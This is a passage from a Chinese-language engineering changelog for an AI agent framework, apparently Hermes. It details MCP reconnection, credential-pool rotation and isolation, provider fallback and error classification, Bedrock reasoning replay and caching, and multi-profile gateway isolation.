profile 的）或永久性停放（凭据被吊销、端点消失）的自动重连尝试每次以同样方式失败，调用者当作阻塞处理，不无限等待（`tools/mcp/manager.py:968` 起的 `mcp_server_reconnecting`）。重连本身的竞态一起收了：进行中的连接加围栏、陈旧的重连事件被处理掉而不是误触发、指数退避可被重连与关停信号立即打断、可写的会话过期调用带失败序号快速止损——死端口不再在第一回合烧满 15 秒重试（`tools/mcp/runtime.py:270` 的 `_wake_if_disconnected_and_wait`）。

MCP 服务器自身的三类现实故障随后各有降级（commit id: 302725e0b7、f0d79f0963、16a78304ac、494e0076f1、786c269f3f、b4ddedee64、893535d503）。其一，mcp 2.x SDK 对每个结果按声明的 outputSchema 重新校验，不符即抛错——可达的文本被丢弃、熔断器记一击，三击后整台服务器被判不可达；现在 `install_lenient_output_validation`（`tools/mcp/structured_output.py:56`）影子化每个会话的校验函数，有声明 schema 的工具缺失或不符 structuredContent 时每对（服务器，工具）记一条警告（`structured_output.py:40`）并原样返回 content，熔断器复位。其二，TS SDK 的 Streamable-HTTP 服务器重启后用 400 "No valid session ID provided" 拒绝旧会话，这个错误不在过期标记表里，之后所有调用一直失败；JSON-RPC 码 -32000 加整句消息匹配收进独立的会话门判定（`tools/mcp/errors.py:672-675`、`:699`，仅 HTTP 传输生效），触发重连，只读工具重试一次、写工具保持至多一次语义。其三，OAuth 令牌文件暂时不可读（权限冲突、Windows 读写碰撞）此前被当作不存在，SDK 会重新注册客户端并要求重新浏览器登录；`_read_json` 改经共享凭据存储读取器（`tools/mcp/auth/storage.py:204-209`），除文件缺失外任何读失败都报错并指名文件，下次连接带着已存状态继续。

**辅助模型路由。** 很多后台小任务不需要主力模型：起会话标题、压缩上下文、识别图片、生成向量、跑 curator 复盘。这些走 `agent/auxiliary_client.py` 的辅助通道，自动降级链：主力服务商 → OpenRouter → Nous Portal → 自定义端点 → Anthropic 官方 → 放弃。每种后台任务可以在配置里单独指定模型；402（余额不足）错误自动落到链条下一环。链条第一环"当前回合的主路由"（主力服务商、模型、base_url、api_key）怎么确定，本身就是多路复用的隔离问题：`set_runtime_main()` 早已把它绑在一个 ContextVar（Python 的上下文变量，每个异步任务或线程上下文各持一份值）里，因为多个网关会话重叠时进程级全局变量不安全；但它同时还发布六个进程级镜像变量与一份兼容快照，主线程上、上下文变量未设置时查询会回退去读镜像——发布方逐字段写、读方不加锁，主线程上的查询与另一个会话的 `set_runtime_main` 同时交错时可能读到 A 会话的 base_url 配 B 会话的 api_key（提交说明称调快线程切换间隔后 3 秒内复现数万次，未独立复现）。镜像、快照、锁、发布函数全部删除，查询只读上下文变量（`agent/auxiliary_client.py:2524-2527`、`:2707-2710`，（commit id: 57d491）、281f3f32e7）：别的线程上做的绑定不会传到这个线程，scoped 绑定在代码块结束后就消失。

**回退切换要让用户知道**（2026-11-18）。主模型失败、备模型接管时，通知改在切换发生的那一刻出现，并带上提供方返回的原始错误（脱敏后截断）——用户看到的不再是事后一句"用过备模型"（commit id: c63773，`agent/auxiliary_client.py:4087`）。后台唤醒的回合不再发这条通知（commit id: 9301e1），被藏下的切换在下一个用户回合开头补披露（commit id: 6802b4，`agent/status_output.py:244`）；消息平台聊天保留通知，失败路由的密钥做了掩码（commit id: 3e9d42）。恢复会话时跟随用户选过的模型：TUI 恢复由备模型接管的聊天回到用户选的那对模型与提供方（commit id: e09f4d），CLI `--resume` 同样恢复（commit id: 735236）；`/model` 之后发生回退再恢复，恢复的模型与保存的路由配对（commit id: 2fee28）；桌面端与 TUI 重新打开时的选择覆盖更早保存的 CLI 路由（commit id: a04a83）；回退回合里保存设置不会丢掉聊天当前的选择（commit id: b97b49）。

**Codex 后端的请求压缩与官方客户端一致**（2026-11-18）。对官方 Codex 后端的 Responses 请求默认用 zstd 压缩请求体，与官方客户端行为相同（配置键 `agent.codex_request_compression`，默认开）；服务端用裸 400 拒绝时，原始请求体保留一份，同一个体转回 plain JSON 重发一次（commit id: 0513e7，`agent/codex_headers.py:108-113`、`agent/codex_headers.py:162`）。profile 可以配置退出压缩（commit id: d6f73c）；配置读取失败各按安全默认走：读不了压缩开关就发 plain JSON（commit id: 02cc4e、5dbf1039d0），400 的响应体读不出来也有收尾路径（commit id: b076b5）。Codex Responses 适配器随后补齐接线（commit id: a41b99 起 4处）：GPT-6.2 及以上的系统提示词作为开头的 developer 输入项发送——与顶层的 instructions 字段相比能吃到服务商的提示词缓存；request_overrides.input 里保留 developer 系统提示词；线格式辅助函数移入适配器；适配器改为延迟导入，避免与 provider 插件的循环导入。Responses 输出的捕获与重放也保了真（commit id: f46b4d 起 3处）：按原顺序重放输出并保留精确的助手文本；捕获时跳过全空的助手消息；拆分 tool_call 批次时保持父输出位置。

**降级链的每个决定改由同一个分类器做出**（commit id: 49165b 起 28处）。aux 的重试、回退、刷新此前各用一套私有的子串判定，`classify_api_error`（`agent/auxiliary_client.py:1118`）只用来给遥测贴标签——日志里写的原因与实际做的动作可能不一致，插件的 `transform_api_error_classification` 钩子与 ProviderProfile 的分类覆盖从未影响过 aux 的决定，判定表也和主循环各漂各的。现在每个失败请求在后端、模型、发送它的池条目这个上下文里分类一次，重试、回退、刷新全按这个结论走；

分类器先补齐了 aux 特有的措辞与形状事实（commit id: 342532）。隔离的精度随之细化到模型一级：凭据池的 peek 带上模型（commit id: 47053c，`agent/credential_pool.py:2161`——当前条目对该模型不可用就跳过取下一个可用的，`agent/auxiliary_client.py:1040` 的 `_peek_pool_entry` 不再先读当前值）；ChatGPT 账号的模型 entitlement 400 只冷却被拒的那个模型（commit id: 54d95d），aux Codex 构建器选池时带上模型，一个模型不可用不再把池 key 从所有 aux Codex 调用手里夺走；

**初始化期的回退备选完整接管自己的运行时**（commit id: 62f3a8、309d5e、995780、a19922、214ce8、36ec39、fe0fc1、78cf6c、a38193、dcbfa4）。主模型配额耗尽后，初始化阶段切到备选档位（fallback rung，回退链上的一级模型配置）此前只换了 `api_mode`，客户端构造、base_url、凭据池、缓存策略与超时仍沿用主模型的配置：切到 Anthropic 备选时仍构造 OpenAI 格式的客户端并在快照主路由时直接抛异常（#141486）；凭据池绑着已耗尽的主模型账号，后续 401/429 恢复去轮换一个已失效的账号；缓存开关按主模型计算，超时照搬主模型的短超时套给配置了 300 秒的备选。现在链式遍历抽进 `agent/agent_init_fallback.py:55` 的 `walk_init_fallback_chain`，按档位构建原生客户端（Anthropic Messages 档位建原生 Anthropic 客户端、保留 base_url）、按档位重算请求超时（Bedrock Mantle 传输层取档位自己的值）、重算缓存策略；凭据池只在这把静态密钥确实存在于目标池里时才保留绑定，否则解绑并按凭据类型给出对应的修复命令——显式 `api_key` 或每次请求动态取 token 的档位强行绑池，下一轮恢复会被池里不相干的静态密钥覆写（`agent/agent_init_fallback.py:93` 的 `bind_init_fallback_runtime`）。修复提示也换成了按情形生成的命令（`agent/turn_failure_copy.py:517-521`），sticky profile 下的命令自动带上 `-p default`（`hermes_constants.py:725-742`）。

**凭据池对 429 与 OAuth 401 的反应各自换了一套规则**（commit id: f5d9fe、21edcb、a9e5ad、8c0d34、f3b8e2、258b40；edc2ab、85de80、ab377a、00c0ab、4b2780、f58d54、3a365f、7f4753、335588、3f5cdd、6f622e、d58878、640848、409559、be493f、43ccb1、797767、fface0、ed331e、f3567b、35aeb1、a78b42）。429 侧：服务商返回数分钟的 `Retry-After` 时，旧逻辑先对同一把密钥无限期等待一轮再轮换，池里其他空闲账号一同闲置（#147070）；现在配额耗尽、或重置等待超过上限且池里有别的可用密钥时，第一次 429 就直接轮换，单密钥的池保留原来的等一次阶梯（`agent/credential_pool_model_cooldowns.py:64` 的 `first_429_rotates`）；`Retry-After` 头的解析优先于响应体里的字段。OAuth 侧的麻烦在"单次使用的刷新令牌"：携带旧令牌的延迟 401 若再发一次刷新请求，会把同进程兄弟刚换到的新令牌直接吊销（#138337）。四重保护：认证失败 episode 在成功后清零，偶发 401 不跨请求累加（`agent/credential_auth_recovery.py:44-49`）；刷新次数达到上限后禁止再发刷新请求、但仍在锁内采纳兄弟已刷出的有效新令牌；达到上限只做冷却标记、保留原始错误码供诊断，不再凭带 terminal 字样的错误码把健康账号永久标成 DEAD（`agent/credential_pool.py:1151-1160`）；锁内重读磁盘采纳兄弟令牌时校验 bearer 已变、状态健康、未临期，不可读的过期时间绝不采纳（`agent/credential_pool.py:1455-1499`），本地已判 DEAD 的条目不因磁盘同步恢复为可用。

**用量仪表的读数与失败随后认领了自己的归属。** usage（配额用量仪表，读各提供方的余量与限流状态）此前的一个毛病是读数挂在错误的键上：Anthropic 的用量解析可能对着 OAuth 登录而不是真正发推理的那把凭据读配额；会话恢复后仪表、刷新与冷却绑的是会话上次见到的凭据与端点。现在 Anthropic 用量先对照推理凭据解析（commit id: c686a06405e），跟随绑定的 OpenRouter key 与提供方自有路由（commit id: 650c1294ef8），读数与失败跨重载与池变化按生效登录键控（commit id: 89a90d6e1bb）；重试失败与冷却归因到发最终请求的那个身份（commit id: bbdce63c775），进行中的用量绑定它出发时的登录（commit id: 1595cb42068），恢复的会话把仪表、刷新与冷却绑到凭据与端点（commit id: 474e8b2a41c），借用的 Anthropic 登录被池冷却时跟随池资格（commit id: dfc64b53d24）。显示侧各有细则：节流的读数带上次读到的日期、登录一切换就丢弃（commit id: 9849b77c012），池化与已过期的 Portal 配额从界面隐藏、复位时刻唤醒选择器芯片（commit id: cc35ba97e09），选择器读取只限已确认的 profile 与路由绑定（commit id: bc0d3582987），桌面端把排队中的配额保持到会话确认应用（commit id: b093f85e3c3）。usage 自己的 429 也被尊重：一次用量 429 扣住所有刷新路径整个 retry-after 期间（commit id: d8e37aaf620），Anthropic 的 429 不再被误报成"没有凭据"（commit id: 7297e7867bf）。

读取侧同窗补了验证链（commit id: 06e917a5d02、1d26b06e1f3、0b2c2e17f55、01076bfe5e1、165a123ff64、7b0dd6dabaa、3abd343c63d）：callable credentials（按回调取凭据的形式）要求提供方显式声明 hook 支持；命令凭据保持不透明、抓取与配置所有权集中一处；镜像凭据对照未展开的提供方声明验证；读取配额前重验所选环境的授予；规范端点所有权与当前 dotenv 授予逐项核对；已验证的原生池与声明的会话绑定保留；待决目录读被围住、凭据目的地逐一验证。

**一个 403 有七种可能的死法**（commit id: 8af179d823、ca93bc3465、538f5a33a2、55025a2e42）。凭据池路径上的 403 判决链（`agent/error_classifier.py:1361`）按优先级依次问：xAI 自家的结构化 spending-limit 码优先；permission 类型的拒绝（不少供应商拿配额错误码当默认 403，配额叙事不可信）先看同一响应体上更具体的地区码或推理码，落到 provider_policy_blocked；账单墙措辞（"Budget limit exceeded" 等）判 billing、需要轮换；供应商自己的地区拒绝判 region_blocked（密钥本身有效，换供应商）；WAF/CDN 挡板（Cloudflare 页面标记）判 upstream_blocked——凭据根本没到供应商手里，此时轮换是错的；workspace 或模型的推理拒绝停止不回退；代理软限流在响应体里写了重置窗口的，按 429 限流处理；都不中才是 auth 回退。跟进修复让判决读 SDK 解包后的响应体（`{"type","code","message"}` 形状），permission 类型保留账单措辞的判定，cron 失败通知对 reasoning_configuration 拒绝给出修复动作。

池的冷却（bench，账号被暂停使用的一段等待时间）此前一刀切——限流即一小时。现在按归一化错误与分类器裁定分出冷却种类（commit id: 6d93e0bb19、943ce78149）：供应商说账户窗口仍开 → transient；带重置时刻 → window；402 与账单类 → quota；瞬态冷却带连击阶梯，静默期后归零（`agent/credential_pool_errors.py:84` 的 `bench_kind`、`:106`、`:115`）。供应商的重置头解析拆成两路：状态旗标无论响应体说了什么都读——429 的响应体声称超限而窗口其实仍开时，一个 1 token 的试探请求就能立刻恢复；重置时刻只在状态确实拒绝且无更具体来源时采纳，两个来源取最早（`agent/provider_error_resets.py:65`、`:76`）。池与外进程的一致性各有各的规矩：轮换目标在池锁外刷新（否则所有取还操作排队等一次令牌请求）；刷新后重读行防被他进程删除；`hermes auth reset` 与 remove 经 reset 标记加模型级冷却一起被活池采纳；会话绝不换回被他进程移除的登录；冷却中的 Codex 配额检查只花一次 refresh token（commit id: ec484c54ac、54d1ac41bd、615fde3815、019c38dcb1、294aa0c41d）。提示词缓存的保温器（warmer，闲置期发 keep-alive 请求维持缓存温度的后台任务）此前重放旧 client，凭据闲置期被轮换后 401 且保温停止；现在按回合循环同样的路径在每条路由上续期凭据，且 401 只续发送它的那一条（`agent/prompt_cache_lifecycle/warmer.py:396`，commit id: 10af83bd0e、459052e9a0、6a6c3cad82）。

**共用 base_url 的命名端点，凭据池按条目归属隔离。** 长期问题：多个命名 provider 条目配同一个 base_url 时，凭据池被串用——A 账户的 key 发给了 B 账户的会话，或在恢复、别名、`/model` 切换后拿到旧 key。现在每个凭据池由拥有它的配置条目决定归属：`_custom_pool_pick`（`hermes_cli/runtime_provider_custom.py:743`）只取绑定到该条目且该端点 origin 的池行；跨 provider、跨端点切换一律不保留旧 key；共享 URL 的恢复路径按记录的 owner 与快照 URL 匹配，占位 `api_key`（配合 `key_env`）不再被误判成另一个账户；别名条目换了端点就自成一条路由。配套地，`ProviderProfile.relay_aware_catalog`（`hermes_cli/models.py:1693`）让插件声明"目录列表读自己的中转或计划主机"——做了声明的条目不进厂商目录，密钥也绝不发给厂商原始主机。代价是路由判定依赖配置读取与冻结快照的一致，配置不可读时退回普通凭据路径（commit id: 3b44efe39b、5c2094f38f 等）。外部 CLI 提供方的登录归属也定了（commit id: f486cf6afe5、5dc2158dde0）：声明 `serves_cli_logins` 的提供方插件接管它服务的 CLI 登录——Claude Code 订阅插件启用时，内建 anthropic 提供方不再借用 `~/.claude/.credentials.json`，选择器与设置页不再出现两个同模型的已登录 Claude 提供方、不再两边刷新同一份轮换授权；只有 home 层（每 profile）插件能声明认领，租约与刷新跳过已保留的 claude_code 行，禁用插件恢复借用行为。应用内登录通道随后补齐（commit id: 890a94f58de、62a0b837ac8、aab61489e9f、c60693b3a7e、2f63e0fb554、df4f9c5101a）：声明 `login_args` 的 profile 可以在应用里发起 CLI 自己的登录——网关宿主 spawn CLI 进程，会话中转 CLI 打印的登录 URL（经录制器接管 BROWSER，CLI 不在宿主上开浏览器）、用户粘贴的码（写入 CLI 的 stdin）与 CLI 的应答，CLI 退出码结束流程，Hermes 全程不读 CLI 的令牌；`login_dir_env_var` 用全新目录重复登录成新账号并记录 `extra.login_dir` 以便再次登录，`login_env` 让插件自选登录环境；应用内登录随网关退出而死，Windows 路径按 PowerShell 字面量引住，陈旧的固定 CLI 覆盖回退 profile 自己的命令。

**轮换与回退链的交接随后重新排了序**（commit id: 7882dd1b1e、39ed81f264、ce6d108091、b5086a04e6、73c7c3f203、631e3030d3、0c65e9eadc、846678df68、fab6ca1a75、2db6260100、39fbc24e36）。主路由连接类失败（套接字没打开，沿异常原因链辨认 httpx 的 `ConnectError`/`ConnectTimeout`，`agent/turn_api_error.py:259` 的 `rebuild_primary_before_fallback`）时，旧逻辑先重建客户端再睡 3-8 秒、然后才进回退链——对同一个死端点重复注定失败的尝试；现在回退链有待发请求时跳过主路由重建，重建与回退的先后决策收进 `settle_unrecovered_error` 一处（`turn_api_error.py:301`）。主传输恢复也认得轮换：`try_recover_primary_transport`（`agent/agent_runtime_helpers.py:731`）在快照写入完成前读取主路由当前持有的池条目，轮换发生时经 `_swap_credential` 重新挂载活密钥（`:756-762`）；池匹配改对快照保存的 owner 记录（自定义路由条目编辑后新密钥不再匹配失败），回退安装失败时回滚到安装前的活路由快照（`agent/route_binding.py:63`），回退一条都没激活时仍补一次主路由重建。代价是异常链辨认依赖 httpx 的异常类型名，跨 SDK 包装层数变化时需要跟着维护。

代刷新借来的 Claude Code 登录时有一处元数据破坏（commit id: db8b6a6584、086e618a29、1008546cc6、3bbab70a18、d987010d6c、76eb053422、0c36f541e0）：刷新曾把 `~/.claude/.credentials.json` 的整个 OAuth 条目替换成纯令牌三元组，丢掉 `subscriptionType` 与 `rateLimitTier`——Claude Code 显示订阅为空并按 API 计费。现在刷新只轮换三元组、保留并合并订阅元数据，token 端点返回的 `scope` 作为 `scopes` 写入文件与 Keychain，没返回就不写；只有轮换那一条登录的元数据被改；Keychain 跟不动的登录绝不花费也绝不误标；经 symlink 共享同一 auth.json 的多个 home 取同一把锁（`agent/anthropic_credentials.py:603`、`:493-512`）。

绑定登录与他进程并发改动的竞态随后各有一条裁定（commit id: 420c68636a0、6298314b118、ff014f8522e、a56c339f84b、ba02a10ce20）：保存之后立即被他进程移除的绑定登录随移除丢弃；文件同步期间被移除的同样丢弃；保存期间被池冷却的借用登录保持冷却；绑定行在刷新锁下重查、不按读取时的旧状态行动；跨更新仍被池持有的绑定行获得续期。凭据池的内部随后拆成独立的包——条目、提供方密钥、活池与种子各归一处（commit id: b2e75613a65）。

回退候选的凭据刷新重建客户端后，失败判给刷新后的模型（commit id: 632edf）；payment 错误打在发请求的那个同宿主自定义端点上（commit id: 3e0dda，不再按主机名错怪会话的 provider）；上游按模型的 429 保留 OpenCode Go 的 key 在其他模型上可用（commit id: ba560a）；Anthropic 池选择带上请求的模型（commit id: cd506a）；回退梯不再重走已经试过的 lane（commit id: 8d7061）。参数修复也学会了存活：修复梯级 strip 掉被拒参数（比如 temperature）之后，凭据刷新或轮换重建的请求此前把被拒参数原样带回去、再被拒一次然后按"模型不兼容"整链放弃；

现在梯级返回自己 strip 过什么，凭据梯级把它们带进每次重建的重试并按"已花费"判定这次失败（commit id: aeaf3d、535477e250b，含 Nous 刷新与限流退避后的存活）。辅助通道的输出上限随后也补了一个声明口（commit id: ff3bf0）：aux 的 `call_llm` 只在 `_forwards_max_tokens` 白名单路由上转发显式 `max_tokens`，插件的外部进程提供方（`process://<id>` 端点）哪个分支都不匹配——这条路由上的压缩摘要器没有上限地跑、提供方默认值生效（#139778）；

现在 `ProviderProfile.forwards_max_tokens` 成了声明式标志（默认 False，`agent/auxiliary_profile_gates.py:24-31` 的判定入口），提供方声明尊重该参数才转发——未验证的子进程提供方（如 copilot-acp）保持省略上限的默认，直到自己的 profile 显式声明。辅助调用的成本归属随后改按实际服务的凭据计（commit id: 1a3106 起 6处）：同提供商重试按服务它的客户端计价；

包装客户端的令牌来源按无密钥计价；客户端对象整体交给归属计算；服务密钥不进凭据对象的 repr 以免泄漏；配置后端不可用或重载失败时保留已有用量行与成本估算。

**自己搭的模型服务器宕机时，错误是可判定的**（2026-10-31 合并）。本地托管运行时（managed local runtime，Hermes 帮你在本机或桌面端起着的模型服务器）没在服务时，此前掉进通用的连接错误堆里，界面只能说"请求失败"；现在有类型化的 `local_runtime_unavailable` 错误码，带 `retryable` 标记（`hermes_cli/runtime_provider_custom.py:585`）——"配置存在但服务器没起"与"网络不通"从此说两种话。桌面端按 60/120/300 秒的退避间隔重检，服务器一恢复就撤下通知；界面的引导文案直接给出启动办法（桌面应用或 `hermes model`），而不是让用户对着一句报错猜。熬过重试循环的超时错误也分阶段说话（commit id: a8c7ec、c41de4d95f）：此前直接冒出 SDK 原文"Request timed out"，既不说连接建没建立、也不说该调哪个设置。现在沿异常的显式 `__cause__` 链找最具体的那个超时——openai SDK 会把连接超时也包成 APITimeoutError——连接阶段提示检查 base_url 与网络路径（`agent/timeout_error_summary.py:56-58`），读取阶段提示调 `providers.<provider>.request_timeout_seconds`；只走 `__cause__` 不走 `__context__`，在 `except ReadTimeout:` 块里抛出的 401 不该被报成超时；两条摘要都保留 "timed out" 字样，cron 失败通知与错误分类器靠它匹配。

**数据用途要求跟着结果走。** 连接器工具的返回结果会带数据用途标记（`tools/connectors/data_use.py:1-5`）：网关在 execute 结果上标 `dataUse.requires`（`no_training` 不得用于训练、`zero_retention` 零留存），Hermes 把它作为工具消息的 `data_use` 元数据存进已有的 display_metadata 列（正文不动，批量取并集，`/branch`、恢复、压缩的拷贝都带着），发给任何模型服务商之前剥掉。只有 Nous 提供方读它：把发出消息的并集算出来，在 chat-completions 和 Anthropic Messages 两条路径上都发 `provider.data_collection=deny`（zero_retention 另加 `zdr`），其他提供方完全看不到这个标记（`plugins/model-providers/nous/__init__.py:34-37`）。服务商用 403 `data_policy_denied` 拒绝时归为独立的不可重试原因、不做降级，提示语告诉用户换端点；对赠送档用户还有一句专门的说明——需要不训练模型的结果会被每个赠送模型拒绝，换模型帮不上忙，得升级、`/compress` 或开新会话（commit id: 9443a4；Hermes 不知道用户的档位，这句话是条件式的）。要求本身挂在派发结果上而不是进程级全局表（commit id: 086984）：每次派发绑一个上下文变量收集器，批量调用的条目并进同一个收集器；没有绑收集器的调用方（execute_code RPC、MCP serve）什么都不记录，此前为防无限增长设的 512 条上限整个不需要了。免费层的 lifetime 试用封顶也接进了失败语义（commit id: dd3b62f96a8）：Nous 网关给免费账号的消息总量设上限，429 `free_trial_used` 无论响应里写多长的等待都按额度用尽处理——回复登录文案、不安排重试、冷却期内的后续回合持续说明；`x-nous-free-messages-remaining` 响应头剩最后 10 条时显示一条粘性倒计时通知，就地更新、Nous 回复不再带头时清除（重建的 agent 在登录后同样清除）。

**提示词缓存的深水区：AWS Bedrock。** Bedrock（亚马逊的模型托管服务）用 ARN（Amazon Resource Name，云资源的唯一身份证号，形如 `arn:aws:bedrock:...:inference-profile/xxx`）标识模型；哪些模型支持提示词缓存靠一张白名单判断，白名单里存的是模型家族名（Claude、Nova）。用户配置的"应用推理配置 ARN"里看不出模型名，直接拿去对白名单必然对不上。修法（`agent/bedrock_adapter.py`）是**先归一化再匹配**：把 ARN 解析出其中包含的真实模型 ID，再查白名单。配套的反向规矩：不在白名单的未知模型一律不发缓存标记（发了会被 Bedrock 整单拒绝）；Bedrock 运行时明确拒绝某个位置的缓存标记时，记住裁定、去掉标记重试一次，不反复撞墙。通用结论：两个值长得再像，格式不统一就匹配不上；先统一格式，再比较。

**Bedrock 上换模型时，前面模型的"思考"该不该重放。** Bedrock 的 Converse 接口（Bedrock 的统一对话 API）会把历史里 assistant 消息的推理内容原样发回去，推理内容分两种：可读的 reasoningText，和加密的 redactedContent 密封块（只有产出它的模型自己能解开）。问题出在会话中途换模型——用户 `/model` 切换，或 GPT 请求失败回退到 Claude：Claude 看到 GPT 的密封块直接拒绝（`Invalid data in redacted_thinking block`），而且这些块留在历史里，之后每次调用都失败；反过来 Claude 换到 GPT，GPT 拒绝可读的 reasoningText（`This model doesn't support the reasoningContent.reasoningText.text field`）。`agent/bedrock_adapter.py:923-928` 用一张"策略 → （进行中工具循环之前的回合怎么处理，循环内怎么处理）"的表回答：

- `signed`（Claude）：前后都原样重放；
- `strip`（DeepSeek-R1、Kimi K3）：之前的回合去掉推理，循环内原样；
- `unsigned`（其他模型）：之前的回合只留可读文本，循环内原样；
- `issuer`（openai.gpt-6 家族，不含接受可读文本的 gpt-oss）：之前的回合与循环内都去掉推理，只有**本模型自己签发**的回合原样重放。

"自己签发"靠一枚印章：每个 Converse 回合的 reasoning_details 里带一条 `bedrock.native_assistant` 记录（`CONVERSE_ISSUER_TYPE`，`bedrock_adapter.py:886`），写着产出这段推理的模型名。被别的模型签发的回合，哪怕在进行中的工具循环里也拿不到原样重放；非 Claude 签发的回合对 Claude 一律不重放推理（commit id: 3aaaba、e49938daf7、32b7af1bab）。老会话里没有印章的回合沿用策略，靠 `_bedrock_converse_call` 里被拒即重发的路径保底。

主轴在这里的表现很具体。gpt-6 家族最初被放进 `strip` 策略，能修 Claude 换 GPT 的拒绝，但 `strip` 会从每个历史回合里删掉 GPT 自己的推理——每来一个新的用户回合，重放的历史就被改写一次，纯 GPT 会话的提示词缓存每回合都 miss。单开 `issuer` 策略的理由就是这一条（commit id: 32b7af 的说明原文）：自己签发的回合原样重放，重放前缀才稳定。一个模型兼容性 bug 的修法，最终由缓存账决定。

**路由身份只有一份清单。** 判断"哪些模型配置项属于路由"（改了配置要不要换路由），以 `gateway/session_route_identity.py` 里的 `ROUTE_BOUND_KEYS` 为唯一清单，覆盖路由、线上协议、上下文窗口和凭据四类（commit id: d9c9fc）。此前有三份手写清单（启动覆盖、`/model` 修改、旧配置迁移各一份）而且互不一致（`context_length`、`api_key_from` 的归属各说各话）——判断只有一个出处，才不会三处答案不同。

**路由的"经验"也跟着路由走**（commit id: 344de9 起 8处）。agent 上有四个标志记录"当前路由拒绝过什么"：reasoning effort 被路由 400 拒过就整段会话不再发 reasoning 字段、disable 被拒就不再降档、要求最低 effort 的路由把 disable 升级为 low、stream_options 被拒的端点不再要流式用量。这些判定此前从不重置——`/model` 切换、回退激活、主路由恢复、凭据轮换换了端点之后，新路由继承旧路由的败绩：吃得下 reasoning effort 的模型被剥掉 reasoning，报流式用量的 provider 丢了 token 结算。新模块 `agent/route_verdicts.py` 把这份清单收拢（`agent/route_verdicts.py:23` 的 `ROUTE_VERDICT_FIELDS`、`:28` 的 `reset_route_verdicts`），四个路由变更点统一调用：switch_model（`agent/agent_runtime_helpers.py:2250`）、回退激活与凭据轮换（`agent_runtime_helpers.py:1177`）、凭据刷新与传输恢复（`agent/client_lifecycle.py:570`、`:648`）——其中按归一化端点判断，端点真的变了才重置、同宿主刷新保留（`:39` 的 `reset_route_verdicts_if_moved`）。判定也不白扔：离开主路由的跳步把判定快照进主路由的存档、恢复时带端点戳，仅当凭据池轮换后仍落在同一端点才放回（`client_lifecycle.py:782-783`）——主路由的败绩不传给下一个主路由，回主路由也不必拿失败请求重新学一遍。配套三处把一次性修复结算改细：reasoning 与加密内容的一次性重试守卫按"路由访问"与"归一化端点"结算，端点变更或池恢复换端点时重新武装（commit id: d1bba7、b6e475170e1、dbac9b34c4c）；

被拒流式的开关改按路由判定、重置到配置的种子值而不是 False（commit id: bff4ba）；带门条件的单回合主路由恢复把端点戳判定放回快照（commit id: 0bfd85）。同窗还补了一道认字的门（commit id: 689739）：认证失败在凭据刷新存活下来之后升级 fallback 链的判定，此前不看分类器的裁定——一个缺了 CLI 登录、换哪个提供方都修不好的失败（#132337）也会被硬推进 fallback 链挨个试；现在分类器的 `should_fallback=False` 裁定被尊重（`agent/turn_recovery.py:1941` 的条件），裁定退出的失败按终态关闭，不再做无效的降级。

会话路由表的保存也从逐条改成了差量（commit id: 6483a42e3b、0ceea304fd、358c56146d、d9766ed42b）：一次保存几千条路由此前就是几千条 upsert 语句；现在全部载荷先序列化，事务内按批判定废弃、一次 DELETE 挑走差异、其余按少量 set 语句批量写（`persistence/sqlite/gateway/routing.py:133` 的 `replace_routing_entries`）；并发保存改指过的路由不再被清扫误删。

**profile 与多路复用。** 多路复用（multiplex）让**一个网关进程同时服务多个 profile**：默认 profile 是你私人用的，另一个给团队 Slack 机器人用，模型、频道、限额完全不同。设计重点在隔离，一张图看清隔离的边界：

```mermaid
flowchart TD
    GW["一个网关进程（多路复用）"] --> P1["profile：私人<br/>自己的目录 / 密钥 / 配置 / 技能 / cron 任务 / state.db"]
    GW --> P2["profile：团队 Slack 机器人<br/>自己的目录 / 密钥 / 配置 / 技能 / cron 任务 / state.db"]
    GW --> P3["profile：…<br/>各自独立"]
    NOTE["隔离规矩：配置不继承（想起步用 --clone）；<br/>max_turns 这类进程级值按 profile 单独读；<br/>密钥读不到就报错，不静默漏到别的 profile"]
    GW -.-> NOTE
```

- 每个 profile 独立读自己的配置，第二个机器人不继承第一个的任何设置。曾有一个 PR 想让 profile 从默认 profile 继承配置，被明确拒绝，理由是"隔离就是设计本身"，想从默认配置起步有 `--clone` 参数。
- `max_turns`（单次任务最多执行几轮）这类一个进程只装得下一个值的设置，必须从各 profile 自己的配置里单独读，否则所有 profile 共享第一个的值。
- 密钥读取在多路复用激活后"读不到就报错"：宁可失败，也不静默漏到别的 profile。
- 密钥不跨 profile 复制：`hermes update` 此前给没有 .env 的具名 profile 原样复制一份默认 profile 的 .env——机器人令牌也在里面，而一个令牌不能被两个适配器同时使用，副 profile 的 Telegram/Discord 于是被标成 duplicate_credential 致命错误、桌面端显示 "Backend telegram down"。现在只写占位头，函数说明写明"密钥按 profile 隔离"（`hermes_cli/profiles.py:1481-1484`、`:1492`，（commit id: 890dda）、f92db3b007）；用户删掉重复令牌后，重建有变动的 profile 前先清掉它已无活跃适配器的平台裁定，不再要等重启（`gateway/run_profile_reconcile.py:276-277`，（commit id: 61ba1f））。
- 生命周期两个坑都有对应处理：profile 改名时，若它正被运行中的多路复用器服务，必须同步取消旧路由（路由表里留着旧名字，消息就会送错或被丢，就像员工改名后工牌没同步就进不了门）；新建 profile 时必须通知运行中的多路复用器重扫，配置文件变了、正在运行的程序并不会自己知道。改名留下的键随后也跟着换（commit id: 1ab6ec、2e1b3558f0、6c8606d51d、557c9b0c52）：profile 改名时，state_meta 的会话策略回执、API 绑定回执与按路由记的本地回执一并按新名字重键（`hermes_state_gateway.py:187` 的 `_rekey_entry`、`:202` 的 `_rekey_session_receipts`、`:833` 的 API 绑定调用），改名后的 profile 保留自己的授权与续接凭证；共享的重键入口顺带证明了改名后 API 会话还能续接。

多路复用的默认值是开的，但开得克制：网关启动时先执行一遍迁移预检，确认多 profile 合并安全才复用；不安全就照旧单 profile 启动并把原因写进日志；配置里显式写死的值从不二次猜疑。附件暂存的归属也按隔离规则走（commit id: c9e8001bb0c、1766dad8a63、f3f9e16f9a7）：受限 profile 的 `attachments.storage: workspace` 此前把文件写进根 profile 的家里，file.attach 回答 attached: true、回合却以"路径属于另一个 Hermes profile"拒收；现在写入前按回合自己的规则判目的地——落在别的 profile 家里的 workspace 存储回退属主的 `attachments/`，不持有别人 home 的 workspace 保持 profile 自己的选择。消息通道的附件引用改按派发属主作用域读取并落成绝对路径——通道的工作区是活配置，附着与提交之间换过目录时，同名的相对引用指到别的文件、模型读到错文件；恢复的消息会话同样补齐附件暂存。

